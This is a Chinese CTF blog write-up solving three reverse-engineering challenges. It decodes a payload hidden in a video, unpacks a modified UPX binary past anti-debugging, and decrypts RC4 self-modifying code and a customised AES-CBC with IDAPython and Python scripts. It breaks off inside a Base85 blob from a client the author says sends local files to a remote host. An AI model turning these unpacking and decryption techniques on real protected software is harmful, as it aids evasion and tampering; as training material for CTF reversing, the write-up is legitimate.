---
title: 软件系统安全赛-华北-初赛re
author: 第二支羽毛
blog_name: Born to Shine
blog_url: https://seeker-fang.github.io/
source_url: https://seeker-fang.github.io/2026/03/16/%E8%BD%AF%E4%BB%B6%E7%B3%BB%E7%BB%9F%E5%AE%89%E5%85%A8%E8%B5%9B-%E5%8D%8E%E5%8C%97-%E5%88%9D%E8%B5%9Bre
published_at: '2026-03-16'
archived_at: '2027-01-01'
category: 03-binary-reverse
tags:
- 传说凤凰涅槃时会掉落两支羽毛
- 一支留给过去
- 另一支是重生的勇气
summary: 软件系统安全赛-华北-初赛re周六打的一个比赛，个人感觉re题好套娃呀 。也可能是因为本人是菜鸡🥲 话不多说，下面是菜鸡的题解，记录一下🤓 re1拿到附件后是一个mp4和一个Loader ELF文件。先对那个ELF文件查壳 无壳，64位，直接ida进行逆向分析。
  这个main函数的逻辑是先检查当前目录是否存在video...
license: 版权归原作者所有
content_hash: sha256:08f092d57d3ae4b1786e59c458bcd8e76f75601264e25f9c088214e54c2a0aae
---

> **原文标题**：软件系统安全赛-华北-初赛re
> **作者 / 博客**：第二支羽毛（[Born to Shine](https://seeker-fang.github.io/)）
> **原文链接**：<https://seeker-fang.github.io/2026/03/16/%E8%BD%AF%E4%BB%B6%E7%B3%BB%E7%BB%9F%E5%AE%89%E5%85%A8%E8%B5%9B-%E5%8D%8E%E5%8C%97-%E5%88%9D%E8%B5%9Bre>
> **发布日期**：2026-03-16 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

周六打的一个比赛，~~个人感觉re题好套娃呀~~ 。也可能是因为本人是菜鸡🥲

话不多说，下面是菜鸡的题解，记录一下🤓

## re1

拿到附件后是一个mp4和一个Loader ELF文件。先对那个ELF文件查壳

![img](./images/01.webp)

无壳，64位，直接ida进行逆向分析。

![img](./images/02.webp)

这个main函数的逻辑是先检查当前目录是否存在video.mp4，如果不存在就打印提示退出，如果存在就把内置的一个base64编码的pyc数据 解码出来，写入文件stager.pyc，然后给他加执行权限，再调用其他函数去运行这个Python 字节码文件。

直接进行base64解码

![img](./images/03.webp)

然后去010里面新建一个16进制文件，把这些16进制复制进去（**使用快捷键Ctrl+Shift+V**），再把文件名改成了1.pyc并保存。

![img](./images/04.webp)

然后去在线网站上将pyc文件转成py文件

```python
from PIL import Image
import math
import os
import sys
import numpy as np
import imageio
from tqdm import tqdm
def file_to_video(input_file, width=640, height=480, pixel_size=8, fps=10, output_file='video.mp4'):
    if not os.path.isfile(input_file):
        return None
    file_size = os.path.getsize(input_file)
    binary_string = ''
    with open(input_file, 'rb') as f:
        for chunk in tqdm(iterable=iter(lambda: f.read(1024), b''), total=math.ceil(file_size / 1024), unit='KB', desc='读取文件'):
            binary_string += ''.join((f'{byte:08b}' for byte in chunk))
    xor_key = '10101010'
    xor_binary_string = ''
    for i in range(0, len(binary_string), 8):
        chunk = binary_string[i:i + 8]
        if len(chunk) == 8:
            chunk_int = int(chunk, 2)
            key_int = int(xor_key, 2)
            xor_result = chunk_int ^ key_int
            xor_binary_string += f'{xor_result:08b}'
        else:
            xor_binary_string += chunk
    binary_string = xor_binary_string
    pixels_per_image = width // pixel_size * (height // pixel_size)
    num_images = math.ceil(len(binary_string) / pixels_per_image)
    frames = []
    for i in tqdm(range(num_images), desc='生成视频帧'):
        start = i * pixels_per_image
        bits = binary_string[start:start + pixels_per_image]
        if len(bits) < pixels_per_image:
            bits = bits + '0' * (pixels_per_image - len(bits))
        img = Image.new('RGB', (width, height), color='white')
        for r in range(height // pixel_size):
            row_start = r * (width // pixel_size)
            row_end = (r + 1) * (width // pixel_size)
            row = bits[row_start:row_end]
            for c, bit in enumerate(row):
                color = (0, 0, 0) if bit == '1' else (255, 255, 255)
                x1, y1 = (c * pixel_size, r * pixel_size)
                img.paste(color, (x1, y1, x1 + pixel_size, y1 + pixel_size))
        frames.append(np.array(img))
    with imageio.get_writer(output_file, fps=fps, codec='libx264') as writer:
        for frame in tqdm(frames, desc='写入视频帧'):
            writer.append_data(frame)
if __name__ == '__main__':
    input_path = 'payload'
    if os.path.exists(input_path):
        file_to_video(input_path)
    else:
        sys.exit(1)
```

它的作用不是“正常生成视频”，而是把一个文件 payload 编码成黑白视频 video.mp4。

这段代码是读取文件payload的全部二进制内容，把每个字节转成8位的二进制字符串，对每个字节做一次固定异或0xAA。

然后把异或的比特流按照1 bit = 1个黑白块，编码进视频帧，输出成 video.mp4。

解码：先读取 video.mp4，然后逐帧提取图像，把每个 8×8 块采样成 1 bit。

黑=1，白=0，拼回 bitstream，每 8 bit 还原成 1 byte。每个 byte 再异或 0xAA，最后输出原始 payload。

解密脚本如下：

```python
import imageio
import numpy as np
from tqdm import tqdm

def video_to_file(
    input_video='video.mp4',
    output_file='payload_restored',
    width=640,
    height=480,
    pixel_size=8,
    threshold=128
):
    reader = imageio.get_reader(input_video)

    bits = []

    grid_w = width // pixel_size
    grid_h = height // pixel_size

    try:
        frame_count = reader.count_frames()
    except Exception:
        frame_count = None

    iterator = range(frame_count) if frame_count is not None else None

    if iterator is not None:
        for i in tqdm(iterator, desc='读取视频帧'):
            frame = reader.get_data(i)
            frame_bits = extract_bits_from_frame(frame, grid_w, grid_h, pixel_size, threshold)
            bits.extend(frame_bits)
    else:
        for frame in tqdm(reader, desc='读取视频帧'):
            frame_bits = extract_bits_from_frame(frame, grid_w, grid_h, pixel_size, threshold)
            bits.extend(frame_bits)

    reader.close()

    restored = bytearray()

    for i in tqdm(range(0, len(bits) - 7, 8), desc='恢复字节'):
        byte_bits = ''.join(bits[i:i + 8])
        value = int(byte_bits, 2) ^ 0xAA
        restored.append(value)

    with open(output_file, 'wb') as f:
        f.write(restored)

    print(f'已恢复文件: {output_file}')
    print(f'恢复字节数: {len(restored)}')
    print('注意：由于原始编码未保存真实长度，文件尾部可能包含少量填充数据')

def extract_bits_from_frame(frame, grid_w, grid_h, pixel_size, threshold):
    if frame.shape[0] != grid_h * pixel_size or frame.shape[1] != grid_w * pixel_size:
        # 如果视频尺寸和预期不完全一致，按最小区域处理
        h = min(frame.shape[0] // pixel_size, grid_h)
        w = min(frame.shape[1] // pixel_size, grid_w)
    else:
        h = grid_h
        w = grid_w

    bits = []

    # 只取 RGB，避免 alpha 干扰
    if frame.ndim == 3 and frame.shape[2] >= 3:
        frame_rgb = frame[:, :, :3]
    else:
        frame_rgb = np.stack([frame] * 3, axis=-1)

    for r in range(h):
        for c in range(w):
            y1 = r * pixel_size
            y2 = y1 + pixel_size
            x1 = c * pixel_size
            x2 = x1 + pixel_size

            block = frame_rgb[y1:y2, x1:x2]
            mean_val = block.mean()

            # 编码时：黑=1，白=0
            bit = '1' if mean_val < threshold else '0'
            bits.append(bit)

    return bits

if __name__ == '__main__':
    video_to_file(
        input_video=r"E:\CTF\华北\re1\video.mp4",
        output_file=r'E:\CTF\华北\re1\payload_restored',
        width=640,
        height=480,
        pixel_size=8,
        threshold=128
    )
```

得到一个elf文件，接着进行逆向分析。

main函数

![img](./images/05.webp)

看到off_4020，发现有很多的16进制字符串

![img](./images/06.webp)

我猜测可能是md5，找个在线网站试试

![img](./images/07.webp)

发现这个是d，dart的字符d。

那这个逻辑就是flag的每一位都是md5，写个爆破更快些。

脚本如下：

```python
import hashlib

hash_list = [
    "8277e0910d750195b448797616e091ad",
    "0cc175b9c0f1b6a831c399e269772661",
    "4b43b0aee35624cd95b910189b3dc231",
    "e358efa489f58062f10dd7316b65649e",
    "f95b70fdc3088560732a5ac135644506",
    "c81e728d9d4c2f636f067f89cc14862c",
    "0cc175b9c0f1b6a831c399e269772661",
    "92eb5ffee6ae2fec3ad71c777531578f",
    "c4ca4238a0b923820dcc509a6f75849b",
    "8fa14cdd754f91cc6554c9e71929cce7",
    "92eb5ffee6ae2fec3ad71c777531578f",
    "c9f0f895fb98ab9159f51fd0297e236d",
    "0cc175b9c0f1b6a831c399e269772661",
    "336d5ebc5436534e61d16e63ddfca327",
    "92eb5ffee6ae2fec3ad71c777531578f",
    "c9f0f895fb98ab9159f51fd0297e236d",
    "eccbc87e4b5ce2fe28308fd9f2a7baf3",
    "cfcd208495d565ef66e7dff9f98764da",
    "336d5ebc5436534e61d16e63ddfca327",
    "a87ff679a2f3e71d9181a67b7542122c",
    "e4da3b7fbbce2345d7772b0674a318d5",
    "e1671797c52e15f763380b45e841ec32",
    "8f14e45fceea167a5a36dedd4bea2543",
    "336d5ebc5436534e61d16e63ddfca327",
    "c9f0f895fb98ab9159f51fd0297e236d",
    "c9f0f895fb98ab9159f51fd0297e236d",
    "eccbc87e4b5ce2fe28308fd9f2a7baf3",
    "cfcd208495d565ef66e7dff9f98764da",
    "336d5ebc5436534e61d16e63ddfca327",
    "1679091c5a880faf6fb5e6087eb1b2dc",
    "1679091c5a880faf6fb5e6087eb1b2dc",
    "4a8a08f09d37b73795649038408b5f33",
    "8f14e45fceea167a5a36dedd4bea2543",
    "e1671797c52e15f763380b45e841ec32",
    "eccbc87e4b5ce2fe28308fd9f2a7baf3",
    "92eb5ffee6ae2fec3ad71c777531578f",
    "eccbc87e4b5ce2fe28308fd9f2a7baf3",
    "e1671797c52e15f763380b45e841ec32",
    "cfcd208495d565ef66e7dff9f98764da",
    "e4da3b7fbbce2345d7772b0674a318d5",
    "0cc175b9c0f1b6a831c399e269772661",
    "cbb184dd8e05c9709e5dcaedaa0495cf",
]

table = {}
for i in range(32, 127):
    ch = chr(i)
    table[hashlib.md5(ch.encode()).hexdigest()] = ch

flag = ''.join(table.get(h, '?') for h in hash_list)
print(flag)
```

![img](./images/08.webp)

## re2

拿到题目附件后，先放到die里面去查壳

![img](./images/09.webp)

发现加了upx壳，放到010里面看看有没有魔改，发现把UPX都换成了CTF，把这些都改回来。

![img](./images/10.webp)

改后保存一下，发现用upx -d 脱不出来，想着去手脱，但是发现有反调试，一用x64dbg打开就会闪退。然后就去用工具XVolkolak.v0.22-Win32去脱壳，发现可以脱掉。

![img](./images/11.webp)

这个脱掉之后就是一个challenge_1.unp.exe文件，直接去ida打开，进行分析。

通过搜索字符串 error: Invalid password! 可以定位关键的逻辑。

![img](./images/12.webp)

大概分析一下，这个是校验口令是不是Str2 “NGeQwv8eCRpINEcO”,如果是的话，就会把一段内置的base64数据进行解码，然后写到一个临时文件（PE文件）里面。但是前面那个 1A30函数 和 1550（）函数分别做了初始化和反脱壳的检测吧，如果检测通过才会提示用户输入字符串然后比较，sub_401660（）是一个base64解密。

这里我选择了直接进行base64解密，然后写入到exe文件。

![img](./images/13.webp)

然后把16进制在010里面新建一个16进制的文本，复制进去，保存后改成1.exe。

![img](./images/14.webp)

继续使用die去查信息，无壳，64位

![img](./images/15.webp)

直接ida启动。继续进行分析

通过搜索字符串可以确定关键的代码处。也就是程序的开始吧，函数sub_401550

![img](./images/16.webp)

这个大概意思是从标准输入读入一行到Buffer，然后计算长度，检查长度是否合法，接着就去调用nullsub_3(Buffer, n240)，这里面才是真正的key校验逻辑，然后根据结果通过qword_40B030去回传状态，S就是成功，F就是输入非法，Error就是校验失败。

那需要接着看nullsub_3

![img](./images/17.webp)

双击后看到程序跳到一大段一大段的数据，很明显，这个可能是smc那种的。

又发现函数里有rc4加密

![img](./images/18.webp)

![img](./images/19.webp)

这个是标准的rc4加密，通过交叉引用可以看到哪里调用了

![img](./images/20.webp)

这个可以说明，这就是smc，程序用标准的rc4去解密一个.mydata段，把unk_4070C0 的**前 32 字节**当成rc4的key。

再对这个函数进行交叉引用可以看到

![img](./images/21.webp)

说明同样的也是对.hello段进行了rc4的自解密。

![img](./images/22.png)

我们可以查到起始和终止的地址，直接写idapython脚本去解密

```python
addr=0x408000
size = 0x409000 - 0x408000
def rc4(data,key):
    #初始化S盒
    S = list(range(256))
    j = 0
    out = []
    #KSA
    for i in range(256):
        j = (j + S[i] +key[i % len(key)]) % 256
        S[i],S[j] = S[j],S[i]

    i=j=0
    for c in data:
        i = (i+1) % 256
        j = (j+S[i]) % 256
        S[i],S[j] = S[j],S[i]
        K=S[(S[i] + S[j])% 256]
        out.append(c ^ K)   #按位异或

    return bytes(out)

key=bytes([
    0xc7, 0xae, 0xd8, 0x6f, 0x92, 0x41, 0x04, 0x45,
    0xa1, 0x48, 0x03, 0xc3, 0x05, 0x14, 0x85, 0x17,
    0x0e, 0x4a, 0xcf, 0x62, 0xd5, 0xe6, 0xd5, 0xbf,
    0x83, 0x4f, 0xed, 0xe1, 0x7c, 0x5a, 0xf0, 0x33
])

data = ida_bytes.get_bytes(addr,size)
dec = rc4(data,key)
ida_bytes.patch_bytes(addr, dec)

print("ok")
addr=0x404000
size =0x406000 - 0x404000
def rc4(data,key):
    #初始化S盒
    S = list(range(256))
    j = 0
    out = []
    #KSA
    for i in range(256):
        j = (j + S[i] +key[i % len(key)]) % 256
        S[i],S[j] = S[j],S[i]

    i=j=0
    for c in data:
        i = (i+1) % 256
        j = (j+S[i]) % 256
        S[i],S[j] = S[j],S[i]
        K=S[(S[i] + S[j])% 256]
        out.append(c ^ K)   #按位异或

    return bytes(out)

key=bytes([
    0xc7, 0xae, 0xd8, 0x6f, 0x92, 0x41, 0x04, 0x45,
    0xa1, 0x48, 0x03, 0xc3, 0x05, 0x14, 0x85, 0x17,
    0x0e, 0x4a, 0xcf, 0x62, 0xd5, 0xe6, 0xd5, 0xbf,
    0x83, 0x4f, 0xed, 0xe1, 0x7c, 0x5a, 0xf0, 0x33
])

data = ida_bytes.get_bytes(addr,size)
dec = rc4(data,key)
ida_bytes.patch_bytes(addr, dec)

print("ok")
```

也可以直接在call 这里下断点，直接动调。

![img](./images/23.webp)

输入个111，然后找到hello段，去进行U结构，P重新定义，就能看到加密逻辑了。

会先进到_BOOL8 __fastcall sub_404EF0(char *a1)函数里面，这就与一开始分析的联系上了，a1就是用户输入的字符串，返回值是0或1（输入正确）。

![img](./images/24.webp)

逻辑是从 `a1` 里读取字符串，一旦碰到 `\0`，说明字符串结束，就去做 padding。然后是PKCS#7 填充。

这个函数校验只处理一个16字节块，接着调用加密函数loc_404CB0。

下面是loc_404CB0函数

![img](./images/25.webp)

这个函数大概是CBC 模式加密。

这个比较重要的地方在于它 能说明`.mydata` 里那 3 块密文不是随便放的，而是：用同一个 AES-256 key，用同一个 IV，按 CBC 链式加密出来的整段数据。

接着就是继续去跟进函数去分析。这个就是一个AES-CBC模式的加密。

sub_404B60：AES-256 单块加密

![img](./images/26.webp)

byte_4071E0：这个函数就是AES 的S盒

sub_404940：AES-256 的密钥扩展

sub_404070：这个是ShiftRows，aes加密里的行变换

sub_404190：这个是MixColumns，aes加密里的列混淆

但这个有魔改的地方，在于

1.自定义 S盒

2，自定义的 RCON。AES-256 标准 RCON 是 [0x01,0x02,0x04,…]，但是程序里用的是：

RCON = [0x9C, 0x10, 0x13, 0x15, 0x19, 0x01, 0x31, 0x51, 0x91, 0x0A, 0x27]

3.在 sub_404A5E 里先把明文块和最后一轮 round key 做 XOR

4.自定义的列混淆

5.不是标准 AES-256 密钥扩展，而是按照 `sub_404940` 实现，每 8 个字（32 字节）循环一次，第 8 的倍数做 rotate + SBOX + RCON XOR，第 4 个做 S盒。

key从 0x408001 开始，到 0x408020 结束

key的下面就是iv和3组密文

![img](./images/27.webp)

写出解密脚本

```python
SBOX = [
    0x63,0x7c,0x77,0x7b,0xf2,0x6b,0x6f,0xc5,0x30,0x01,0x67,0x2b,0xfe,0xd7,0xab,0x76,
    0xca,0x82,0xc9,0x7d,0xfa,0x59,0x47,0xf0,0xad,0xd4,0xa2,0xaf,0x9c,0xa4,0x72,0xc0,
    0xb7,0xfd,0x93,0x26,0x36,0x3f,0xf7,0xcc,0x34,0xa5,0xe5,0xf1,0x71,0xd8,0x31,0x15,
    0x04,0xc7,0x23,0xc3,0x18,0x96,0x05,0x9a,0x07,0x12,0x80,0xe2,0xeb,0x27,0xb2,0x75,
    0x09,0x83,0x2c,0x1a,0x1b,0x6e,0x5a,0xa0,0x52,0x3b,0xd6,0xb3,0x29,0xe3,0x2f,0x84,
    0x53,0xd1,0x00,0xed,0x20,0xfc,0xb1,0x5b,0x6a,0xcb,0xbe,0x39,0x4a,0x4c,0x58,0xcf,
    0xd0,0xef,0xaa,0xfb,0x43,0x4d,0x33,0x85,0x45,0xf9,0x02,0x7f,0x50,0x3c,0x9f,0xa8,
    0x51,0xa3,0x40,0x8f,0x92,0x9d,0x38,0xf5,0xbc,0xb6,0xda,0x21,0x10,0xff,0xf3,0xd2,
    0xcd,0x0c,0x13,0xec,0x5f,0x97,0x44,0x17,0xc4,0xa7,0x7e,0x3d,0x64,0x5d,0x19,0x73,
    0x60,0x81,0x4f,0xdc,0x22,0x2a,0x90,0x88,0x46,0xee,0xb8,0x14,0xde,0x5e,0x0b,0xdb,
    0xe0,0x32,0x3a,0x0a,0x49,0x06,0x24,0x5c,0xc2,0xd3,0xac,0x62,0x91,0x95,0xe4,0x79,
    0xe7,0xc8,0x37,0x6d,0x8d,0xd5,0x4e,0xa9,0x6c,0x56,0xf4,0xea,0x65,0x7a,0xae,0x08,
    0xba,0x78,0x25,0x2e,0x1c,0xa6,0xb4,0xc6,0xe8,0xdd,0x74,0x1f,0x4b,0xbd,0x8b,0x8a,
    0x70,0x3e,0xb5,0x66,0x48,0x03,0xf6,0x0e,0x61,0x35,0x57,0xb9,0x86,0xc1,0x1d,0x9e,
    0xe1,0xf8,0x98,0x11,0x69,0xd9,0x8e,0x94,0x9b,0x1e,0x87,0xe9,0xce,0x55,0x28,0xdf,
    0x8c,0xa1,0x89,0x0d,0xbf,0xe6,0x42,0x68,0x41,0x99,0x2d,0x0f,0xb0,0x54,0xbb,0x16,
]

INV_SBOX = [
    0x52,0x09,0x6a,0xd5,0x30,0x36,0xa5,0x38,0xbf,0x40,0xa3,0x9e,0x81,0xf3,0xd7,0xfb,
    0x7c,0xe3,0x39,0x82,0x9b,0x2f,0xff,0x87,0x34,0x8e,0x43,0x44,0xc4,0xde,0xe9,0xcb,
    0x54,0x7b,0x94,0x32,0xa6,0xc2,0x23,0x3d,0xee,0x4c,0x95,0x0b,0x42,0xfa,0xc3,0x4e,
    0x08,0x2e,0xa1,0x66,0x28,0xd9,0x24,0xb2,0x76,0x5b,0xa2,0x49,0x6d,0x8b,0xd1,0x25,
    0x72,0xf8,0xf6,0x64,0x86,0x68,0x98,0x16,0xd4,0xa4,0x5c,0xcc,0x5d,0x65,0xb6,0x92,
    0x6c,0x70,0x48,0x50,0xfd,0xed,0xb9,0xda,0x5e,0x15,0x46,0x57,0xa7,0x8d,0x9d,0x84,
    0x90,0xd8,0xab,0x00,0x8c,0xbc,0xd3,0x0a,0xf7,0xe4,0x58,0x05,0xb8,0xb3,0x45,0x06,
    0xd0,0x2c,0x1e,0x8f,0xca,0x3f,0x0f,0x02,0xc1,0xaf,0xbd,0x03,0x01,0x13,0x8a,0x6b,
    0x3a,0x91,0x11,0x41,0x4f,0x67,0xdc,0xea,0x97,0xf2,0xcf,0xce,0xf0,0xb4,0xe6,0x73,
    0x96,0xac,0x74,0x22,0xe7,0xad,0x35,0x85,0xe2,0xf9,0x37,0xe8,0x1c,0x75,0xdf,0x6e,
    0x47,0xf1,0x1a,0x71,0x1d,0x29,0xc5,0x89,0x6f,0xb7,0x62,0x0e,0xaa,0x18,0xbe,0x1b,
    0xfc,0x56,0x3e,0x4b,0xc6,0xd2,0x79,0x20,0x9a,0xdb,0xc0,0xfe,0x78,0xcd,0x5a,0xf4,
    0x1f,0xdd,0xa8,0x33,0x88,0x07,0xc7,0x31,0xb1,0x12,0x10,0x59,0x27,0x80,0xec,0x5f,
    0x60,0x51,0x7f,0xa9,0x19,0xb5,0x4a,0x0d,0x2d,0xe5,0x7a,0x9f,0x93,0xc9,0x9c,0xef,
    0xa0,0xe0,0x3b,0x4d,0xae,0x2a,0xf5,0xb0,0xc8,0xeb,0xbb,0x3c,0x83,0x53,0x99,0x61,
    0x17,0x2b,0x04,0x7e,0xba,0x77,0xd6,0x26,0xe1,0x69,0x14,0x63,0x55,0x21,0x0c,0x7d,
]

# 样本里的自定义 Rcon
RCON = [0x9C, 0x10, 0x13, 0x15, 0x19, 0x01, 0x31, 0x51, 0x91, 0x0A, 0x27]

def xtime(x: int) -> int:
    x <<= 1
    if x & 0x100:
        x ^= 0x11B
    return x & 0xFF

def gf_mul(a: int, b: int) -> int:
    r = 0
    for _ in range(8):
        if b & 1:
            r ^= a
        a = xtime(a)
        b >>= 1
    return r

def inv_shift_rows(state):
    t = state[:]
    return [
        t[0],  t[13], t[10], t[7],
        t[4],  t[1],  t[14], t[11],
        t[8],  t[5],  t[2],  t[15],
        t[12], t[9],  t[6],  t[3],
    ]

def inv_mix_columns(state):
    out = state[:]
    for c in range(4):
        i = c * 4
        a0, a1, a2, a3 = state[i:i+4]
        out[i+0] = gf_mul(a0, 14) ^ gf_mul(a1, 11) ^ gf_mul(a2, 13) ^ gf_mul(a3, 9)
        out[i+1] = gf_mul(a0, 9)  ^ gf_mul(a1, 14) ^ gf_mul(a2, 11) ^ gf_mul(a3, 13)
        out[i+2] = gf_mul(a0, 13) ^ gf_mul(a1, 9)  ^ gf_mul(a2, 14) ^ gf_mul(a3, 11)
        out[i+3] = gf_mul(a0, 11) ^ gf_mul(a1, 13) ^ gf_mul(a2, 9)  ^ gf_mul(a3, 14)
    return out

def expand_key_256_custom(master_key: bytes):
    # 对应 sub_404940，key 必须是 0x408001~0x408020 共 32 字节
    words = [list(master_key[i:i+4]) for i in range(0, 32, 4)]
    i = 8
    while i < 60:
        temp = words[i - 1].copy()
        if i % 8 == 0:
            temp = temp[1:] + temp[:1]
            temp = [SBOX[x] for x in temp]
            temp[0] ^= RCON[i // 8 - 1]
        elif i % 8 == 4:
            temp = [SBOX[x] for x in temp]

        prev = words[i - 8]
        words.append([prev[j] ^ temp[j] for j in range(4)])
        i += 1

    round_keys = []
    for r in range(15):
        rk = []
        for w in words[r*4:(r+1)*4]:
            rk.extend(w)
        round_keys.append(bytes(rk))
    return round_keys

def aes256_decrypt_block_custom(block: bytes, key: bytes) -> bytes:
    rks = expand_key_256_custom(key)
    state = list(block)

    # 对应 sub_404A5E
    state = [x ^ y for x, y in zip(state, rks[14])]

    for r in range(13, 0, -1):
        state = inv_shift_rows(state)
        state = [INV_SBOX[x] for x in state]
        state = [x ^ y for x, y in zip(state, rks[r])]
        state = inv_mix_columns(state)

    state = inv_shift_rows(state)
    state = [INV_SBOX[x] for x in state]
    state = [x ^ y for x, y in zip(state, rks[0])]
    return bytes(state)

def cbc_decrypt(ciphertext: bytes, key: bytes, iv: bytes) -> bytes:
    out = bytearray()
    prev = iv
    for i in range(0, len(ciphertext), 16):
        c = ciphertext[i:i+16]
        p = bytes(x ^ y for x, y in zip(aes256_decrypt_block_custom(c, key), prev))
        out.extend(p)
        prev = c
    return bytes(out)

def pkcs7_unpad(data: bytes) -> bytes:
    pad = data[-1]
    if not (1 <= pad <= 16):
        raise ValueError("invalid padding")
    if data[-pad:] != bytes([pad]) * pad:
        raise ValueError("invalid padding bytes")
    return data[:-pad]

if __name__ == "__main__":
    # key：从 0x408001 开始，到 0x408020 结束
    key = bytes.fromhex(
        "c23012ab39101833f8ed4e468da15d8d"
        "8cfbf0726899dc7c846e7ecf32bbdaf8"
    )

    iv = bytes.fromhex(
        "aeba0dbbca267f9906ed7c70e38d8b11"
    )

    ciphertext = bytes.fromhex(
        "9b5e1e8fd7c34362a23786c0ce3d3cf4"
        "c3b688ff3c9c13d2bb6f49ceff59a25c"
        "36e4619e6061c3bb3f63af003b3d8da7"
    )

    plaintext = cbc_decrypt(ciphertext, key, iv)
    print("plaintext hex :", plaintext.hex())
    print("plaintext raw :", plaintext)

    unpadded = pkcs7_unpad(plaintext)
    print("unpadded hex  :", unpadded.hex())
    print("unpadded raw  :", unpadded)
```

![img](./images/28.webp)

## re3

拿到附件后是两个，1个是pcap流量，还有1个是client文件，先去DIE里面去查。

![img](./images/29.webp)

这个是python语言写的，用了PyInstaller工具打包，那就是把这个用*Pyinstxtractor*工具变成pyc文件，然后pyc文件再去转py文件。

我是直接用的在线网站去做了，<https://pyinstxtractor-web.netlify.app/>

这是转pyc的，结果如下

![img](./images/30.webp)

把client.pyc接着去转成py文件，我用的在线网站

<https://pylingual.io/view_chimera?identifier=b393e33eea44717799a7f11e7119cefdf1e03ab2ca18d21080fd120297248226>

转出的结果如下所示

![img](./images/31.webp)

这只是第一部分，大概是先做了一个反调试检测，然后把一大段Base85 编码内容存放在 `_1667` 中，再通过 `_obf_exec(...)` 去动态执行第二部分。在第二部分会导入crypt_core，得到一段密钥，对本地的文件进行处理后，通过TCP socket去发往远端。

接着对这些内容进行base85解码

```bash
import base64

_1667 = """UurNQJs@mhZDM3$Iv^-BFd$waF)}tOAS)m!H8L<DB_J|3DGFa|F(5r4Y+-F;WMMiWC^0oSAYLFbI5a6BD<CL1GB6+|AT=~83SVk6AUz;#VQpe$VLBivGdCb!ATlW+D<CK~I5!|AATl*63SVk7AUz;#VQpe$VLBivH!>hzATcpADIhB#C^R=TASEC(FewUOYBV4{AZ%f6Vq{@DASf|6Gaz0dI5H_9D<CK`H8&t7AU8893SVk9AUz;#VQpe$VLBivF)=qFULZ0sGbtb|ASg34F(4%%H8d#-UurfWJs@mhZDM3$Iv^-AG%_GwAT%~9AS)m!I5ajOB_K01DGFa|Hy}MAY+-F;WMMiWC^9i1ULY|vI4K}2ASg64H6SG*H#aE?UurlYJs@mhZDM3$Iv^-9GdUn$ATcvEDIhB#C^RxRASEC&F)0dPYB?Z1AZ%f6Vq{@DASg04H6UIfHZmz7D<CK|F*6_~AUHKC3SVk5Fd#i3Y+-F;WMMiWC^9rMAYLFgH7Ot~ASgIFG9V=&GcYL%UurQiAUz;#VQpe$VLBivGBO}uAT>BCAS)m!H#9IHB_K69DGFa|F)|=MAZ%f6Vq{@DASf|2IUrsjGBh|TAS)m!H#adLB_KC6DGFa|F*6`NAZ%f6Vq{@DASg01IUrsjGBYqKAS)m!GBz?GB_K94DGFa|F*G1OAZ%f6Vq{@DASf|6AYLFiIVm73ASgC6G9V=&GdL*<UurQmAUz;#VQpe$VLBivGBP<JULZ0sH7Ot~ASg37IUpq<GBqg*UurQnAUz;#VQpe$VLBivF)=Y9ULZ3wDIhB#C^R!OASEC*FewUOYB4t;Js@mhZDM3$Iv^-CF(6(bF*GtMAS)m!H8C<EB_J{}DGCZ>Y+-YAAYV^nW-~W8HaZF*ARr)QWo95>UukY>bYEX6b7gF1DLM)uARr(hARr)fWo%|HUv?lpAU8EJ3LqdLAY^4`AYW}Lb7gF1DLM)uARr(hARr)eWps6NZXk1IY-TQBb|5MsH3|wNAun}vaxY?OZZBnSb|7$hbZBpGGYSf6ZE$aLbRctYV{2t}3TbU{Z*p`XYIARH3TbU{Z*p`XZ*vN1ZE$aLbRctia|&r~aBp&SAZTH8Xl!X>3TbU{Z*p`XbZKp63JP<1b1raUbZ9PVZgXXFbSN+^Aa8RnaA9<4E@WwPZeeX@C~tEvaA9<4E@WwPZeeX@C~tEvaA9<4E@5JGaA9<4C|_S@X>4U*UnwamDGF(AaBp&SAY*cQaCBc|Z*pY{3JPOvVRLgJLv?d>Z*4+hb7eL(Itm~lARt3kQ&dk)UqMVzNI^nHR3JSdUvFh7A~-xeLQHRKF;#L>eP2>OGB<ftZEbTgWNKAOCVMD1OmlldaBVwdKxIl%Sz19Ya#TolG;nWyVRtn(IZHxeRd+vYNN_|#R%d8(S0hVOaw04sI5R9DGBGqPATc*73LqdLAX8L9PDDXcL|;KnP)I>SMN}X?ASenTARr(hARr)LZ)GSVFlK6dWM)cFUqeqpKV>O5ZZuv^Z$2hIGgMw)S5z@VSyx4IM^tWFSSd3}Hb#7YLwa?2BSBeYa87U}N-au$VmnqvYd1kzbXIg&HDh{xA}k;{Gb|u7F*Gb7F*hj+ARr(hDGDGUARt9fLr+9SUsORtOhq6)AaitbE^T3JWpr|3ZgVJ8R6$NeK~h9tK}=9cK|)1TEFeQwQ&dk)UqMVzNI^nHR4ED|ARr(_MMF<SMPF1wLQF*<Js@**axQIQYh`qDVQzCMLse5$PfcGzOi)NcLPb<8AX8L9PDDXcL|;KnP)I>SMN}yY3LqdLAV6bmVRLhBWprq7WC|c4ARuIAW*}r`V{c?-C}V7MEFffIbYVImb98bkAT2&1VtI6Bb2<tjARr(hARr)VZE$aLbRc43b7eL(3JM?~ARr(hARu#eWM5)7G$1`7WMOn+E_8BXZgXs5bY&=GY;!I|MMF<SMPF1wLQF*|3LqdLARr(hAaZ4Nb#iVXVqtS-HZ(3`HZ){qV{c?-D06gVUt%^iDGCY-Q$<o%MN(f#Pg7JNJs=_?3R6W=Rz*@@P)|}+AUz;CIXO8BOGQ~<LN+uYJs@9iWhf#;H%&oxaAadObW%c1AvH2<b~IOQaDGT^Wne)xPBmb3KQ(SoVp%Ipel}2gHFso2DtSFcBzjSHA$VFMEFd^DEFdy5G%O%7Hz^8BMOh#{AVYO?bZ>1!VRL0RG%jRiV{c?-C`(0IUqUuCDGEkOOhr>)R8L=1MNUK@Js?|OZ)GSVNiA@FMs`yvaWG|VL?SF8I5R9DGBGqPATc*7EFfQRWhf#-C@n%tUpzuKPa-TJI5R9DGBGqPATc*7EFfQRWhf#;Bu#iybXqw%du44zA}k;{Gb|u7F*Gb7F*hk)3JMBjWo95>Z*XC8b!A_4a&=`WDLM)uARr)LcpyC>FbW_bARuOMav)!6AZczOa$#;~WhgN)Fey3;ARr(hARr(hUw9xZJs@9cASxgzUuhsMAYW-9D<Cl`3LqdLAaZ4Nb#iVXUw9xsJs>a&3JPRpW*}d0aA9$EWnX4tY;$EODLM)uARr)LVJskDVjw*rH7p=E3Lq